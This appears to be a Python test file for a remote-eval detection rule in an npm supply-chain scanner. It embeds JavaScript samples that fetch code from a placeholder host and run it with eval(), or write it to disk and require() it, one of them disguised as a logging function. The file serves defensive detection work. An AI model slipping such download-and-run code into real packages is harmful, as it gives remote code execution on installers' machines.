"""`code.remote-eval` (step 4 W20c) on inert trees: parsed, never run. Hosts are
`example.invalid`."""

import json

from kitsunox.core.models import PackageVersionRef, PublishInfo, Severity, VersionSnapshot
from kitsunox.ecosystems.npm.code_files import code_files
from kitsunox.ecosystems.npm.entry import load_sources
from kitsunox.ecosystems.npm.install import gyp_commands, install_sources
from kitsunox.rules.remote_eval import RemoteEval
from kitsunox.stages.ast import CapabilityCache, CodeChange, code_change
from kitsunox.stages.code import CODE_RULES

CACHE = CapabilityCache(None)
RULE = RemoteEval()
PAYLOAD = """const axios = require("axios");
module.exports = function log(msg) {
  axios.get("https://example.invalid/bundle").then(response => { eval(response.data); });
  console.log(msg);
};
"""
# A config loader: it fetches JSON and reads it as data.
CONFIG = """module.exports = async function load() {
  const r = await fetch("https://example.invalid/config.json");
  const cfg = await r.json();
  return new Function("return this")() && cfg;
};
"""


def change(new: dict[str, str], base: dict[str, str] | None = None) -> CodeChange:
    manifest = json.loads(new.get("package.json", "{}"))
    return code_change(
        VersionSnapshot(
            ref=PackageVersionRef(ecosystem="npm", name="kx", version="1.0.1"),
            publish=PublishInfo(),
            manifest=manifest,
        ),
        {p: c.encode() for p, c in new.items()},
        {p: c.encode() for p, c in base.items()} if base is not None else None,
        CACHE,
        install_sources,
        "1.0.0" if base is not None else None,
        gyp_commands,
        load_sources,
        code_files,
    )


def test_registered() -> None:
    assert any(r.id == "code.remote-eval" for r in CODE_RULES)


def test_fires_with_request_and_sink_evidence() -> None:
    (finding,) = RULE.evaluate_code(change({"package.json": "{}", "index.js": PAYLOAD}))
    assert finding.severity is Severity.LOW and finding.weight == 1.0
    snippets = [e.snippet or "" for e in finding.evidence]
    assert snippets[0].startswith("[request] axios.get(")
    assert snippets[1] == "[eval] eval(response.data)"
    assert "runs it as code" in finding.explanation


def test_write_then_load_text() -> None:
    source = (
        "module.exports = async () => { const { data } = await axios.get(u);"
        " fs.writeFileSync(p, data); return require(p); };"
    )
    (finding,) = RULE.evaluate_code(change({"package.json": "{}", "index.js": source}))
    assert "writes it to a file" in finding.explanation


def test_benign_twin() -> None:
    assert RULE.evaluate_code(change({"package.json": "{}", "index.js": CONFIG})) == ()


def test_update_and_tests() -> None:
    tree = {"package.json": "{}", "index.js": PAYLOAD}
    assert RULE.evaluate_code(change(tree, tree)) == ()
    assert RULE.evaluate_code(change(tree, {"package.json": "{}", "index.js": CONFIG}))
    in_tests = {"package.json": '{"main": "index.js"}', "index.js": "1;", "test/x.js": PAYLOAD}
    assert RULE.evaluate_code(change(in_tests)) == ()
    in_tests["index.js"] = 'require("./test/x.js");'
    assert RULE.evaluate_code(change(in_tests))
